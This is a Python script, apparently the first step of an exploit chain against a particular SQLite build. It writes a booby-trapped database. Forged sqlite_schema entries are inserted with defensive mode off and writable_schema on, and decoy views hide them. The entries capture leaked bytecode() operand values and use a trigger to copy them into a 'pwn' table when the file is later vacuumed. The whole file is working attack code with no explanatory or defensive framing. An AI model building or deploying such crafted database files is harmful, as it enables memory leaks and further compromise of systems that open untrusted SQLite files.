#!/usr/bin/env python3
"""Step 1: pass-1 table `lp` from bytecode() leak + trigger reads lp, writes pwn.
Run: VACUUM main INTO out.db (READONLY, sim_xz)."""
import os, sqlite3, subprocess, sys

SQLITE = "/tmp/dyn-payload/sqlite3_354"
DB = sys.argv[1] if len(sys.argv) > 1 else "/tmp/dyn-payload/s1.db"


def run(db, sql):
    p = subprocess.run([SQLITE, db], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s\n%s" % (p.returncode, p.stderr, p.stdout))
    return p


if os.path.exists(DB):
    os.remove(DB)
run(DB, """CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft(a) VALUES('hello world');
CREATE TABLE src(x);
INSERT INTO src VALUES(1);
CREATE VIEW lp AS SELECT 'decoy_lp' AS v;
CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z;
""")
trap = """.dbconfig defensive off
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',2,'CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode(''SELECT rowid FROM ft'') WHERE opcode=''VOpen''');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,'CREATE TABLE IF NOT EXISTS pwn(z)');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','src',0,'CREATE TRIGGER tr AFTER INSERT ON src BEGIN INSERT INTO pwn SELECT v FROM lp; INSERT INTO pwn VALUES(''sink-ok''); END');
PRAGMA writable_schema=RESET;
"""
run(DB, trap)
print("built", DB)
